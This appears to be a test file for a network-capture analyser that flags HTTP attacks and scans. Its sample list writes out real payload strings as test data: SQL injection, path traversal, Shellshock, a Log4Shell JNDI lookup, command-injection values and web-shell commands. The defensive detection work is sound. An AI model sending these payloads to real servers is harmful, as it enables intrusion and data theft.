"""--http's findings and --webrequests' reasons, one small capture for each.

A finding needs the answer: the same injection is HIGH where the server took
it and MEDIUM where it refused. What a capture shows by itself (a scanner's
name, a web shell's parameter) must not be confused with ordinary traffic,
so the harmless twin stands beside each sample.
"""

from __future__ import annotations

import base64
from pathlib import Path
from urllib.parse import parse_qsl, urlsplit

import pytest
from scapy.all import IP, TCP, Ether, Raw, wrpcap  # type: ignore

import pcapper.http as http_module
from pcapper.http import analyze_http
from pcapper.web_attacks import attacks_in, client_of, scanner_of
from pcapper.webrequests import analyze_webrequests

CLIENT, SERVER, PUBLIC = "10.0.0.5", "10.0.0.80", "93.184.216.34"
OK, MISSING, REFUSED = "200 OK", "404 Not Found", "403 Forbidden"
BROWSER = {"User-Agent": "Mozilla/5.0 (Windows NT 6.1; Win64; x64) Firefox/115.0", "Accept": "*/*", "Accept-Language": "en"}


def _capture(tmp_path: Path, exchanges, name="web") -> Path:
    """One connection per exchange: (request line, headers, body, answer[, client[, server]])."""
    packets = []
    for index, (line, headers, body, answer, *ends) in enumerate(exchanges):
        client, server = (*ends, *(CLIENT, SERVER)[len(ends):])
        sport = 40000 + index
        head = {"Host": server, **headers, **({"Content-Length": str(len(body))} if body else {})}
        request = (f"{line} HTTP/1.1\r\n" + "".join(f"{key}: {value}\r\n" for key, value in head.items()) + "\r\n" + body).encode("latin-1")
        packets.append(Ether() / IP(src=client, dst=server) / TCP(sport=sport, dport=80, flags="PA", seq=100, ack=700) / Raw(request))
        if answer:
            status, _, page = answer.partition("|")
            reply = f"HTTP/1.1 {status}\r\nContent-Length: {len(page)}\r\n\r\n{page}".encode("latin-1")
            packets.append(Ether() / IP(src=server, dst=client) / TCP(sport=80, dport=sport, flags="PA", seq=700, ack=100 + len(request)) / Raw(reply))
    for index, packet in enumerate(packets):
        packet.time = 1_700_000_000.0 + index * 3
    path = tmp_path / f"{name}.pcap"
    wrpcap(str(path), packets)
    return path


def _found(tmp_path, *exchanges, name="web"):
    summary = analyze_http(_capture(tmp_path, exchanges, name), show_status=False)
    assert not summary.errors
    return [(item["severity"], item["summary"], item["details"]) for item in summary.detections if not item.get("from")]


def _titles(tmp_path, *exchanges, name="web"):
    return [(severity, title) for severity, title, _details in _found(tmp_path, *exchanges, name=name)]


# --- one request ---------------------------------------------------------------------
FORM = {"Content-Type": "application/x-www-form-urlencoded"}
ATTACKS = [
    ("SQL injection", "/v/?id=1%27+OR+%271%27%3D%271", {}, ""), ("SQL injection", "/v/?id=1%2520union%2520select%25201", {}, ""),
    ("Path traversal", "/v/?page=../../../../etc/passwd", {}, ""), ("Path traversal", "/cgi-bin/.%2e/.%2e/.%2e/bin/sh", {}, ""),
    ("Shellshock", "/cgi-bin/status", {"user-agent": "() { :;}; echo x"}, ""), ("Log4Shell", "/", {"x-api-version": "${jndi:ldap://h/a}"}, ""),
    ("Command injection", "/p?ip=8.8.8.8%7Cwhoami", {}, ""), ("Command injection", "/ping", FORM, "host=8.8.8.8%60id%60"),
    ("Command injection", "/p?ip=1%26%26cd+/tmp%3Bsh+x", {}, ""), ("Command injection", "/p?ip=1%3Bcat%24%7BIFS%7D/etc/hosts", {}, ""),
    ("Web shell command", "/up/a.php?cmd=whoami", {}, ""),
]
HARMLESS = [
    ("/ads?c=0.5&x=0&cmd=process_search", {}, ""), ("/a?u=../../x.js", {}, ""), ("/login?redirect_uri=http://localhost:8080/cb", {}, ""),
    ("/q?s=union+of+workers+select+committee", {}, ""), ("/q?q=O'Brien+and+sons", {}, ""), ("/p", FORM, "comment=I+like+it;+see+you&name=O%27Neil"),
    ("/x", {"content-type": "text/html"}, "<script>alert(1)</script>"), ("/a?tpl=${title}", {}, ""), ("/r?x=1;cat=5;ping=3", {}, ""),
    ("/art?album=Greatest+Hits+%7C+CD+Remix+Compilation", {}, ""), ("/a?t=News+%7C+cat+videos+%7C+id+card", {}, ""),
]


@pytest.mark.parametrize("what, uri, headers, body", ATTACKS)
def test_attacks_are_named(what, uri, headers, body) -> None:
    headers = {key.lower(): value for key, value in headers.items()}
    found = [attack.what for attack in attacks_in("POST" if body else "GET", uri, headers, parse_qsl(urlsplit(uri).query), body)]
    assert any(what.split()[0].lower() in name.lower() for name in found), found


@pytest.mark.parametrize("uri, headers, body", HARMLESS)
def test_ordinary_requests_hold_no_attack(uri, headers, body) -> None:
    headers = {key.lower(): value for key, value in headers.items()}
    assert not attacks_in("POST" if body else "GET", uri, headers, parse_qsl(urlsplit(uri).query), body)


def test_tools_are_known_by_the_name_they_send() -> None:
    assert scanner_of("Mozilla/5.0 (compatible; Nmap Scripting Engine; http://nmap.org/book/nse.html)") == "Nmap"
    assert scanner_of("Fuzz Faster U Fool v2.1.0") and scanner_of("sqlmap/1.8 (https://sqlmap.org)") and scanner_of("Mozilla/4.0 (Hydra)")
    assert client_of("Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) WindowsPowerShell/5.1.19041.1682") == "PowerShell"
    assert not scanner_of(BROWSER["User-Agent"]) and not client_of(BROWSER["User-Agent"])


# --- one finding ---------------------------------------------------------------------
def test_an_attack_is_graded_by_the_answer(tmp_path) -> None:
    line = "GET /view.php?page=../../../../etc/passwd"
    ((severity, title, details),) = _found(tmp_path, (line, BROWSER, "", OK + "|root:x:0:0:root:/root:/bin/bash"))
    assert (severity, title) == ("high", "Path traversal in a web request") and details.startswith("the answer holds the server's /etc/passwd")
    assert _titles(tmp_path, (line, BROWSER, "", MISSING), name="refused") == [("warning", "Path traversal in a web request, refused")]
    assert _titles(tmp_path, (line, BROWSER, "", ""), name="silent") == [("warning", "Path traversal in a web request, no answer seen")]


def test_a_command_to_a_web_shell_and_the_upload_before_it(tmp_path) -> None:
    boundary = "x7"
    upload = (f'--{boundary}\r\nContent-Disposition: form-data; name="f"; filename="up.php"\r\nContent-Type: image/png\r\n\r\n'
              f"placeholder\r\n--{boundary}--\r\n")
    titles = _titles(tmp_path, ("POST /upload", {**BROWSER, "Content-Type": f"multipart/form-data; boundary={boundary}"}, upload, OK),
                     ("GET /img/up.php?cmd=whoami", BROWSER, "", OK + "|www-data"))
    assert set(titles) == {("high", "Server-side script uploaded to a web server"), ("high", "Command sent to a web shell")}


def test_a_scan_is_named_by_its_tool_or_by_the_pages_it_misses(tmp_path) -> None:
    nmap = {"User-Agent": "Mozilla/5.0 (compatible; Nmap Scripting Engine; http://nmap.org/book/nse.html)"}
    assert _titles(tmp_path, ("GET /", nmap, "", OK)) == [("warning", "Web server probed with Nmap")]
    assert _titles(tmp_path, ("GET /", nmap, "", OK, PUBLIC, SERVER), name="outside") == [("low", "Web server probed with Nmap")]
    search = [(f"GET /dir{i}/", BROWSER, "", MISSING) for i in range(20)]
    assert _titles(tmp_path, *search, name="search") == [("warning", "Web server searched for pages")]
    assert not _titles(tmp_path, *search[:19], name="few")


def _logon(user, password, answer):
    token = base64.b64encode(f"{user}:{password}".encode()).decode()
    return ("GET /admin", {**BROWSER, "Authorization": f"Basic {token}"}, "", answer)


def test_guessed_logons_on_the_scale_of_all_reports(tmp_path) -> None:
    no = "401 Unauthorized"
    guesses = [_logon("admin", f"guess{i}", no) for i in range(10)]
    assert _titles(tmp_path, *guesses, name="g") == [("high", "HTTP password guessing")]
    assert _titles(tmp_path, *guesses, _logon("admin", "Right2", OK), name="w") == [("critical", "HTTP password guessing, one accepted")]
    assert _titles(tmp_path, *(_logon(f"user{i}", "Winter2026", no) for i in range(5)), name="s") == [("high", "HTTP password spraying")]
    assert _titles(tmp_path, *guesses[:3], name="t") == [("low", "HTTP logon refused")]
    form = [("POST /login", {**BROWSER, **FORM}, f"user=admin&password=guess{i}", OK + "|Wrong password") for i in range(10)]
    assert _titles(tmp_path, *form, name="f") == [("high", "Web form password guessing")]


def test_a_program_that_poses_as_a_browser_is_told_by_windows_itself(tmp_path) -> None:
    """Which version is the host's own: the one that Windows names when it
    checks a certificate, not the one most hosts were told."""
    lie = {**BROWSER, "User-Agent": BROWSER["User-Agent"].replace("NT 6.1", "NT 10.0")}
    asks = [(f"GET /{i}", lie, "", OK, CLIENT, f"93.184.216.{40 + i}") for i in range(3)]
    check = ("GET /crl", {"User-Agent": "Microsoft-CryptoAPI/6.1"}, "", OK, CLIENT, PUBLIC)
    ((severity, title, details),) = _found(tmp_path, ("GET /", BROWSER, "", OK, CLIENT, PUBLIC), *asks, check)
    assert (severity, title) == ("warning", "Program poses as a browser")
    assert "names Windows 10 or 11 to 93.184.216.40" in details and "runs Windows 7, as its certificate checks say" in details
    bare = {"User-Agent": BROWSER["User-Agent"]}
    assert _titles(tmp_path, ("GET /ca", bare, "", OK, CLIENT, PUBLIC), name="bare") == [("warning", "Program poses as a browser")]
    assert not _titles(tmp_path, ("GET /", BROWSER, "", OK, CLIENT, PUBLIC), name="browser")


def test_downloads_by_windows_own_tools(tmp_path) -> None:
    shell = {"User-Agent": "Mozilla/5.0 (Windows NT; Windows NT 10.0; en-US) WindowsPowerShell/5.1.19041.1682"}
    assert ("warning", "PowerShell fetched from a public host") in _titles(tmp_path, ("GET /a", shell, "", OK, CLIENT, PUBLIC))
    updater = {"User-Agent": "Microsoft BITS/7.8", "Host": "updates.example.net"}
    assert _titles(tmp_path, ("GET /a", updater, "", OK, CLIENT, PUBLIC), name="bits") == [("low", "BITS fetched from a public host")]


def test_own_address_lookups_shared_cookies_and_tunnels(tmp_path) -> None:
    lookup = ("GET /", {"Host": "api.ipify.org", "User-Agent": "Go-http-client/1.1"}, "", OK + "|8.8.4.4", CLIENT, PUBLIC)
    assert _titles(tmp_path, lookup) == [("warning", "Host asks a web service for its public address")]
    cookie = {**BROWSER, "Cookie": "PHPSESSID=a81bc81bdead4e5dabff90865d1e13b1"}
    two = [("GET /a", cookie, "", OK, "10.0.0.6"), ("GET /b", cookie, "", OK, "10.0.0.7")]
    ((severity, title, details),) = _found(tmp_path, *two, name="cookie")
    assert (severity, title) == ("warning", "One session cookie used by two hosts") and details.startswith("10.0.0.7 sends ")
    # The same few words for everybody are no session.
    counter = {**BROWSER, "Cookie": "s_sess=%20s_cc%3Dtrue%3B%20s_sq%3D%3B"}
    assert not _found(tmp_path, ("GET /a", counter, "", OK, "10.0.0.6"), ("GET /b", counter, "", OK, "10.0.0.7"), name="counter")
    assert _titles(tmp_path, ("CONNECT mail.example.net:25", {}, "", "200 Connection established"), name="tunnel") == [
        ("warning", "Proxy opened a connection to port 25")]


def test_a_request_without_a_host_header_keeps_its_server(tmp_path) -> None:
    packet = (Ether() / IP(src=CLIENT, dst=SERVER) / TCP(sport=40000, dport=80, flags="PA", seq=1) / Raw(b"GET /status.cgi HTTP/1.0\r\n\r\n"))
    packet.time = 1_700_000_000.0
    path = tmp_path / "bare.pcap"
    wrpcap(str(path), [packet])
    assert list(analyze_http(path, show_status=False).url_counts) == [f"http://{SERVER}/status.cgi"]


def test_a_request_sent_again_is_one_request(tmp_path) -> None:
    """Retransmitted requests counted as new ones, and every client's
    requests were counted twice."""
    from scapy.all import rdpcap

    path = _capture(tmp_path, [("GET /", BROWSER, "", OK)])
    first, answer = rdpcap(str(path))
    again = tmp_path / "again.pcap"
    wrpcap(str(again), [first, first, answer])
    summary = analyze_http(again, show_status=False)
    assert (summary.total_requests, summary.total_responses) == (1, 1) and dict(summary.client_counts) == {CLIENT: 1}


def test_more_pairs_of_hosts_than_are_followed_are_said(tmp_path, monkeypatch) -> None:
    monkeypatch.setattr(http_module, "MAX_HTTP_CONVERSATIONS", 1)
    path = _capture(tmp_path, [("GET /", BROWSER, "", OK, "10.0.0.6"), ("GET /", BROWSER, "", OK, "10.0.0.7")])
    summary = analyze_http(path, show_status=False)
    assert any("pairs of hosts" in error and "PCAPPER_MAX_HTTP_CONVERSATIONS" in error for error in summary.errors)
    assert summary.total_requests == 2


# --- --webrequests -------------------------------------------------------------------
def test_the_reasons_are_said_in_plain_words(tmp_path) -> None:
    path = _capture(tmp_path, [
        ("GET /p?ip=8.8.8.8%7Cwhoami", BROWSER, "", OK), ("GET /setup.exe", BROWSER, "", OK, CLIENT, PUBLIC),
        ("GET /login?user=bob&password=x1", BROWSER, "", OK), ("GET /index.html", BROWSER, "", OK)])
    summary = analyze_webrequests(path, show_status=False)
    assert [[kind for kind, _text in item.marks] for item in summary.requests] == [["attack"], ["program", "bare address"], ["logon"], []]
    text = " | ".join(text for item in summary.requests for _kind, text in item.marks)
    assert "Command injection" in text and "fetches a program (setup.exe)" in text and "password sent in clear text (URL field password)" in text
    assert summary.marked_requests == 3 and len(analyze_webrequests(path, show_status=False, high_only=True).requests) == 3
